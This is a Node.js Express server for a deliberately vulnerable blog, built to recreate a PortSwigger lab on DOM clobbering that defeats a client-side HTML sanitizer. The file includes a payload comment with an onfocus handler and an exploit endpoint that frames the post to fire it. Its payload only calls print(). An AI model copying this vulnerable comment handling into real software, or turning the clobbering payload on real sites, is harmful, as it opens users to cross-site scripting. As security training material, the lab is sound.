/*
 * Blog server — VULNERABLE version (port 5100)
 *
 * PortSwigger Lab: "Clobbering DOM attributes to bypass HTML filters" (EXPERT)
 *
 * This is a simple blog with posts and a comment system. Comments are
 * sanitized CLIENT-SIDE by the HTMLJanitor library (janitor.js) before
 * being rendered. The server stores and serves the raw comment HTML.
 *
 * VULNERABILITY (client-side):
 *   The HTMLJanitor sanitizer iterates `element.attributes` in a for-loop.
 *   If a comment contains <form id=x><input id=attributes></form>, the
 *   DOM clobbering mechanism shadows `form.attributes` with the <input>
 *   element, making `form.attributes.length` undefined. The filter loop
 *   never runs, so dangerous attributes like `onfocus=print()` survive.
 *
 * The exploit chain:
 *   1. Attacker posts a comment: <form id=x tabindex=0 onfocus=print()><input id=attributes>
 *   2. HTMLJanitor tries to sanitize but the clobbering breaks the filter.
 *   3. The comment is rendered with onfocus=print() intact.
 *   4. Exploit server embeds an iframe pointing to the blog post.
 *   5. After load, iframe src gets #x appended → browser focuses <form id=x>.
 *   6. onfocus fires → print() is called.
 */

const express = require('express');
const path = require('path');

const app = express();
const PORT = parseInt(process.env.PORT) || 5100;

app.use(express.urlencoded({ extended: true }));
app.use(express.json());

// In-memory storage for comments per post.
const comments = {}; // { postId: [commentHtml, ...] }

// Serve the vulnerable HTMLJanitor library.
app.get('/janitor.js', (req, res) => {
    res.sendFile(path.join(__dirname, 'janitor.js'));
});

// Blog posts (static).
const POSTS = [
    { id: 1, title: 'Welcome to the blog', body: 'This is the first post. Feel free to leave a comment!' },
    { id: 2, title: 'Security tips', body: 'Always sanitize your HTML input. Or do you?' },
    { id: 3, title: 'Deep dive into DOM', body: 'The DOM is full of surprises. Named properties can shadow built-in ones.' },
];

// Home page — list of posts.
app.get('/', (req, res) => {
    let html = `<!DOCTYPE html>
<html>
<head>
  <title>Security Blog</title>
  <script src="/janitor.js"></script>
  <style>
    body { font-family: sans-serif; max-width: 800px; margin: 0 auto; padding: 20px; }
    .post { border: 1px solid #ccc; padding: 15px; margin: 10px 0; border-radius: 4px; }
    .comment { background: #f5f5f5; padding: 10px; margin: 5px 0; border-left: 3px solid #888; }
    #comment-form { margin: 20px 0; }
    textarea { width: 100%; height: 80px; }
  </style>
</head>
<body>
  <h1>Security Blog</h1>
`;
    for (const post of POSTS) {
        html += `  <div class="post">
    <h2><a href="/post?postId=${post.id}">${post.title}</a></h2>
    <p>${post.body}</p>
  </div>\n`;
    }
    html += `</body></html>`;
    res.send(html);
});

// Blog post page — shows post + comments (sanitized client-side).
app.get('/post', (req, res) => {
    const postId = parseInt(req.query.postId) || 1;
    const post = POSTS.find(p => p.id === postId) || POSTS[0];
    const postComments = comments[postId] || [];

    // Comments are stored as raw HTML strings. The CLIENT sanitizes them
    // using HTMLJanitor before inserting into the DOM. This is the pattern
    // used in the original PortSwigger lab.
    let commentsJson = JSON.stringify(postComments);

    let html = `<!DOCTYPE html>
<html>
<head>
  <title>${post.title} — Security Blog</title>
  <script src="/janitor.js"></script>
  <style>
    body { font-family: sans-serif; max-width: 800px; margin: 0 auto; padding: 20px; }
    .comment { background: #f5f5f5; padding: 10px; margin: 5px 0; border-left: 3px solid #888; }
    #comments { margin-top: 20px; }
    textarea { width: 100%; height: 80px; }
  </style>
</head>
<body>
  <h1>${post.title}</h1>
  <p>${post.body}</p>
  <p><a href="/">&larr; Back to all posts</a></p>

  <h2>Comments</h2>
  <div id="comments"></div>

  <h3>Leave a comment</h3>
  <form id="comment-form" onsubmit="submitComment(event)">
    <textarea id="comment-text" placeholder="Write your comment (HTML allowed)..."></textarea><br>
    <button type="submit">Post comment</button>
  </form>

  <script>
    // Stored raw comment HTML from the server.
    var rawComments = ${commentsJson};

    // Render comments: each is sanitized by HTMLJanitor before insertion.
    var commentsDiv = document.getElementById('comments');
    for (var i = 0; i < rawComments.length; i++) {
      var clean = HTMLJanitor.sanitize(rawComments[i]);
      var wrapper = document.createElement('div');
      wrapper.className = 'comment';
      wrapper.appendChild(clean);
      commentsDiv.appendChild(wrapper);
    }

    function submitComment(e) {
      e.preventDefault();
      var text = document.getElementById('comment-text').value;
      // Send to server via fetch (stored as raw HTML, sanitized on render).
      fetch('/comment?postId=${postId}', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ comment: text })
      }).then(function() {
        location.reload();
      });
    }
  </script>
</body>
</html>`;
    res.send(html);
});

// POST a comment.
app.post('/comment', (req, res) => {
    const postId = parseInt(req.query.postId) || 1;
    const commentHtml = req.body.comment || '';
    if (!comments[postId]) comments[postId] = [];
    comments[postId].push(commentHtml);
    res.json({ ok: true });
});

// Exploit server simulation endpoint — serves a page that embeds the blog
// post in an iframe and auto-focuses the clobbered element.
// This simulates the "exploit server" from the PortSwigger lab.
app.get('/exploit', (req, res) => {
    const postId = parseInt(req.query.postId) || 3;
    const targetHost = req.query.host || `localhost:${PORT}`;    const html = `<!DOCTYPE html>
<html>
<head><title>Exploit</title></head>
<body>
<iframe src="http://${targetHost}/post?postId=${postId}"
        onload="setTimeout(()=>this.src=this.src+'#x',500)"></iframe>
</body>
</html>`;
    res.send(html);
});

app.listen(PORT, () => {
    console.log(`Vulnerable blog server running on http://localhost:${PORT}`);
});
